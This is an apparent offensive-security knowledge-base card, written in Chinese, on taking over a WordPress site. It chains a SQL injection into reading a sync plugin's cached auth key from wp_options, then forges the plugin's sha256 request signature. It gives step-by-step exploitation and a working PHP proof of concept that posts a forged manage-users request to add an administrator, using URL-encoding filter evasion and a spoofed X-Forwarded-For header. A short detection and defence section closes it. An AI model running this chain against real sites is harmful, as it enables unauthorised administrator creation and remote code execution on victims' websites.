---
id: web-generic-auth-wordpress-sync-plugin-cache-key-sqli-signed-manage-users-admin
title: SQL 注入读 WordPress 同步插件认证缓存（wp_options 中序列化的 user_id+key）→ 按 sha256(user_id.action.json(args).key.salt) 伪造签名调 manage-users 动作新增管理员
type: scenario
domain: web
path: web/generic/auth
technique: sqli-read-sync-plugin-auth-cache-forge-signed-manage-users-admin
tags:
- web
- wordpress
- plugin
- sqli
- credential-leak
- signature-forgery
- admin
- rce-chain
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: 2.05.02/2.05.03 修复（原文标记，未给受影响区间）
verification:
  verified_by: verifier-V1498
  verified_at: '2026-12-22T01:43:22+08:00'
  notes: 已对照译文核对：SQL 注入读 wp_options 中同步插件缓存（user_id 与 key 的 PHP 序列化串）、hash=sha256(user_id.action.json_encode(args).key.salt)、POST request=<json> 到同步入口（含 %74 冗余编码与 X-Forwarded-For）、manage-users 加 administrator，均与原文示例脚本一致；品牌与选项名已匿名化。已修正原文未给出的 action 名。affected_versions 按原文修复版本标记设置（2.05.02/2.05.03）。dedup 仅自身命中，其余 related。未复现 PoC。
url: /docs/web/generic/auth/web-generic-auth-wordpress-sync-plugin-cache-key-sqli-signed-manage-users-admin/
draft: false
kb_aliases:
- wp_options 同步插件缓存 密钥
- SQL注入 读认证密钥 加管理员
- 同步插件认证缓存 签名冒用
- WordPress 插件签名 API 伪造
---

## 一句话结论

如果站点启用了某 WordPress 同步管理插件，它的认证缓存以 PHP 序列化串存于 `wp_options`（option 名形如 `<sync-plugin>-sync-cache`，含 `i:用户id;a:...{s:3:"key";s:10:"<key>";...}`）：拿到 SQL 注入后 `SELECT option_value FROM wp_options WHERE option_name='<sync-plugin>-sync-cache'` 即可读出 user_id 与该插件的认证 key，再按它自己的算法 `sha256(user_id . action . json_encode(args) . key . salt)` 计算 hash，POST 到插件同步入口（形如 `/?<sync-plugin>-sync-request=1`）的 `request` JSON 即可冒充已认证站点调用 `manage-users` 动作——新增一个 administrator 账号（或安装/激活插件），原文以此把 SQLi 打成管理员+RCE。

## 原理

- **认证缓存被 DDL 到 DB**：同步类插件把站点与该服务之间的握手凭据（user_id、随时间更新的 key、timestamp）缓存在 `wp_options` 的序列化选项里。SQL 注入可读任意表，因此一次盲注/联合查询就能把它拖出来（原文示例 `SELECT option_value FROM wp_options WHERE option_name='<sync-plugin>-sync-cache'`，响应形如 `s:15:"authentications";a:1:{i:123;a:4:{s:3:"key";s:10:"<KEY>";s:9:"timestamp";...`）。
- **签名方案**：请求体为 `request=json_encode({action, arguments, user_id, salt, hash})`，`hash=sha256(user_id . action . json_encode(args) . key . salt)`；同请求带 `user_id` 与 `salt`。攻击者已知 user_id、action、args、salt 与 key → 能算出完全合法的 hash。
- **为什么成立**：插件把 key 缓存在可被 SQL 读出、且不加密的选项里；签名只能证明“请求知悉 key”，而注入已让 key 泄露 → 鉴权被等价于被绕过。
- **环境绕过细节**：原文的 PoC 把 URL 查询串做成冗余编码（如末端字母写成 `%74`）以绕过硬编码校验，并伪造 `X-Forwarded-For: 123.1.2.3`（同因）；这两点在目标有同类过滤时照做。

## 触发条件

- 独立前提：已有可读数据的 SQL 注入（本文中即 [[web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind]]）。
- 站点启用了该同步插件（激活状态）。
- 同步入口对外可达（`/?<sync-plugin>-sync-request=1`）。

## 利用步骤

1. 用 SQLi 读 `wp_options` 中该同步插件的缓存：`SELECT option_value FROM wp_options WHERE option_name='<sync-plugin>-sync-cache'`（或直接 dump `wp_options` 搜带 `key`/`authentications` 的选项）。
2. 从序列化串取 `i:<uid>` 与 `s:3:"key";s:<n>:"<KEY>"`（必要时取 timestamp）。
3. 按 `hash=sha256(uid.action.json_encode(args).key.salt)` 计算签名；组装 `{action, arguments, user_id, salt, hash}` 的 request JSON。
4. POST 到同步入口（`request=<json>`），`action=manage-users`、`arguments.add=[[{user_login, user_pass, user_email, role:administrator}]]` → 新增管理员；或按原文所述借该插件的函数安装/激活 WordPress 插件取 RCE（原文未给出对应 action 名）。
5. 用新管理员登录后台。

## PoC

```php
<?php
// 已知：$user_id、$key（SQLi 读出）；构造新增管理员请求
$user_id = '<uid>'; $key = '<KEY>'; $action = 'manage-users';
$args = ['add' => [[['user_login'=>'newadmin','user_pass'=>'newpass',
                     'user_email'=>'a@b.c','role'=>'administrator']]]];
$salt = 'A';
$hash = hash('sha256', $user_id . $action . json_encode($args) . $key . $salt);
$data = 'request=' . json_encode([
    'action'=>$action, 'arguments'=>$args, 'user_id'=>$user_id, 'salt'=>$salt, 'hash'=>$hash,
]);
$c = curl_init();
curl_setopt($c, CURLOPT_URL, 'https://target.site/?<sync-plugin>-sync-reques%74=1');
curl_setopt($c, CURLOPT_HTTPHEADER, ['User-Agent: Mozilla', 'X-Forwarded-For: 123.1.2.3']);
curl_setopt($c, CURLOPT_POSTFIELDS, $data);
echo curl_exec($c);
```

## 变体与关联

- 入口 SQLi：[[web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind]]（本文）与其它 WP SQLi-到-RCE 卡。
- 拿数据库后接管 WP 的其它路：[[web-php-wordpress-db-hash-update-plugin-credential-harvest]]、[[web-php-wordpress-db-password-reuse-admin-login]]。
- 泛化：任何“把 API 密钥/会话 token 存在 wp_options、以简单拼接 hash 校验请求”的插件，在 SQLi 后都能被此模式冒用；先 dump wp_options 搜 serialized 的 key/authentications 值是关键动作。

## 检测与防御

- 检测：对 wp_options 的大字段（option_value 巨大/含序列化）的异常 SELECT；请求 `/?<sync-plugin>-sync-request=1`（含 %xx 冗余编码）及 X-Forwarded-For 异常；随后新增 administrator、安装/激活插件。
- 防御：修 SQLi（根因）；不要把长期认证 key 缓存在 DB 明文选项里（加密/放文件并严控读权限）；同步入口做 IP 白名单/一次性签名（带非对称签名与 timestamp 过期）；禁用/移除未用同步插件。
